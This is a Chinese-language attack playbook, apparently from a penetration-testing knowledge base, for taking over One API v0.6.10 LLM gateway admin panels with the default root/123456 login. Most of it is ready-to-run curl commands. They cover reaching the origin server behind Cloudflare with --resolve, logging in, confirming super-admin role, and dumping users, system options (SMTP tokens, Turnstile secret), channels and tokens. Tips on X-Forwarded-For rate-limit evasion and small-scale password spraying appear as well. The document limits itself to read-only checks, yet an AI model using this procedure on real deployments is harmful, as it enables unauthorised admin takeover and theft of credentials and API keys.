# One API v0.6.10 root/123456 弱凭据 → 超级管理员后台接管

> 适用：one-api（songquanpeng/one-api）系 LLM API 聚合网关，管理面走 `/api/user/login`。
> 本例为 v0.6.10；新版 one-api / new-api 分支的接口形态略有差异（见文末差异表）。

## 0. 前置条件

- 能访问到**真实应用**。域名常前置 Cloudflare，普通解析访问只到边缘或默认 vhost 桩 ——
  必须拿到源站 IP，用 `--resolve` 把 Host 指到源站（否则拿到的 3B `ok` 是默认桩，不是应用）。
- 实例允许口令登录：`GET /api/status` 中 `turnstile_check=false`，且 option 里 `PasswordLoginEnabled=true`。
- 无需任何 Cookie / Token / 验证码。

## 1. 真伪基线：该 Host 在源站上是不是真应用

```bash
SRC=<源站IP>; HOST=api.example.com
# 对照 A：未知 Host 与裸 IP —— 常见 200/3B "ok"（md5 eff5bc1e...），是默认桩
curl -sS -k --noproxy '*' --resolve zz-random-<rand>.example.com:443:$SRC https://zz-random-<rand>.example.com/
curl -sS -k --noproxy '*' "https://$SRC/"

# 对照 B：目标 Host —— 应为真实 SPA 首页（数 KB，title=One API，server: openresty）
curl -sS -k --noproxy '*' --resolve $HOST:443:$SRC -o /dev/null -w '%{http_code} %{size_download}\n' "https://$HOST/"

# 指纹
curl -sS -k --noproxy '*' --resolve $HOST:443:$SRC "https://$HOST/api/status"
```

期望：

```json
{"data":{"system_name":"One API","version":"v0.6.10","turnstile_check":false,
         "email_verification":false,"server_address":"http://localhost:3000"},"success":true}
```

`server_address=http://localhost:3000` 说明容器内 3000 端口，经 openresty 反代到 443。

## 2. 弱凭据验证（首发一组，不做字典）

```bash
curl -sS -k --noproxy '*' --resolve $HOST:443:$SRC -c jar.txt \
  -H 'Content-Type: application/json' \
  -d '{"username":"root","password":"123456"}' \
  "https://$HOST/api/user/login"
```

命中回显（HTTP/1.1 200，约 317B）：

```
set-cookie: session=<REDACTED>; Path=/; Max-Age=2592000
{"data":{"id":1,"username":"root","display_name":"Root User","role":100,"status":1},"message":"","success":true}
```

失败回显（200，约 78B，注意 one-api 甚至不区分"用户不存在/口令错"）：

```json
{"message":"用户名或密码错误，或用户已被封禁","success":false}
```

## 3. 决定性对照（不可省）

同一端点各打一发，必须都失败，否则结论不是"弱口令"而是"登录逻辑无校验"：

```bash
curl -sS -k --noproxy '*' --resolve $HOST:443:$SRC -H 'Content-Type: application/json' \
  -d '{"username":"root","password":"zz_wrong_<rand>"}' "https://$HOST/api/user/login"
curl -sS -k --noproxy '*' --resolve $HOST:443:$SRC -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"admin"}'        "https://$HOST/api/user/login"
```

## 4. 会话有效性 + 超管身份

```bash
curl -sS -k --noproxy '*' --resolve $HOST:443:$SRC -b jar.txt "https://$HOST/api/user/self"
```

```json
{"data":{"id":1,"username":"root","role":100,"quota":500000000000000,"used_quota":0,
         "group":"default","access_token":"<REDACTED>"},"success":true}
```

- `role=100` = 超级管理员（one-api：1=普通用户，10=管理员，100=root）。
- `access_token` 是明文下发的 API Key，可直接当 `Authorization: Bearer` 调 `/v1/*`；属敏感值，取证时脱敏。

## 5. 后台数据面只读取证

```bash
B="https://$HOST"; C="curl -sS -k --noproxy '*' --resolve $HOST:443:$SRC -b jar.txt"
$C "$B/api/user/?p=0&page_size=100"
$C "$B/api/option/"
$C "$B/api/channel/?p=1&page_size=100"
$C "$B/api/token/"
$C "$B/api/redemption/"
$C "$B/api/log/"
```

本实例结果：

| 端点 | 结果 | 含义 |
|---|---|---|
| `/api/user/?p=0&page_size=100` | 200 / 372B，仅 1 个账号 root(role=100) | 后台用户面可枚举 |
| `/api/option/` | 200 / 10203B，47 项系统配置 | 可读并可改系统设置 |
| `/api/channel/?p=1&page_size=100` | 200 / 39B `{"data":[],"success":true}` | 0 渠道（未接上游 key） |
| `/api/token/` | 空数组 | 0 令牌 |
| `/api/redemption/` | 空数组 | 0 兑换码 |
| `/api/log/` | 空数组 | 0 调用日志 |

`/api/option/` 中值得盯的字段：`PasswordLoginEnabled`、`RegisterEnabled`、`SMTPAccount/SMTPServer/SMTPToken`、
`TurnstileSecretKey`、`GroupRatio`、`ServerAddress`。

## 6. 判定标准（四条缺一不可）

1. `/api/status` 返回真实 version（而非 3B `ok`）——确认打到应用而非默认桩；
2. 登录 `success:true` 且下发 `set-cookie: session=`——凭据成立；
3. 错误口令 / `admin/admin` 均 `success:false`——排除"登录无校验"；
4. `/api/user/self` 200 且 `role=100`——会话可用且确为超管。

## 7. 常见失败原因

- **未 `--resolve` 源站**：打到 Cloudflare 边缘或默认 vhost，回 3B `ok` 或 403 —— 最常见假阴性。
- **本机存在 HTTP(S) 代理**：请求被改写或 TLS EOF，务必 `--noproxy '*'`。
- **429 / CriticalRateLimit**：one-api 系按真实出口 IP 分桶（约 20 发/20min），停手或换实例；伪造 `X-Forwarded-For` 在部分版本可换桶键（见库内"new-api 登录限速绕过"条目），但不要在真实目标上刷量。
- **`turnstile_check=true`** 或 `PasswordLoginEnabled=false`：此路不通，转 SSRF/配置泄露/未授权面。
- **root 已改密/改名**：先看失败文案是否提供用户名存在性差分，再决定是否做少量喷洒（配额 ≤5 组）。

## 8. 版本 / 分支差异

| 项 | one-api v0.6.x | new-api / 定制 fork |
|---|---|---|
| 指纹字段 | `/api/status` → `system_name:"One API"`, `version` | 同结构，version 形如 `0.4.0` / `v0.7.0-rc.11` / `v33.x` |
| 登录端点 | `POST /api/user/login` | 同 |
| 会话 | `session` Cookie | 同 |
| 角色值 | root=100 / admin=10 / user=1 | 同 |
| 限速 | 有 CriticalRateLimit（IP 桶） | 部分 fork 改成用户名桶、部分可 XFF 换桶 |

## 9. 边界

- 只做 1 组有效口令 + 2 组对照（共 3 发登录请求），远低于 ≤50 次/入口的约束。
- 取证全程只读：不建用户、不改 option、不建渠道/令牌、不调 `/v1` 推理接口。
- 若实例为空壳（0 渠道 / 0 令牌 / 0 兑换码 / 0 日志），危害应表述为"后台接管能力"而非"数据泄露"。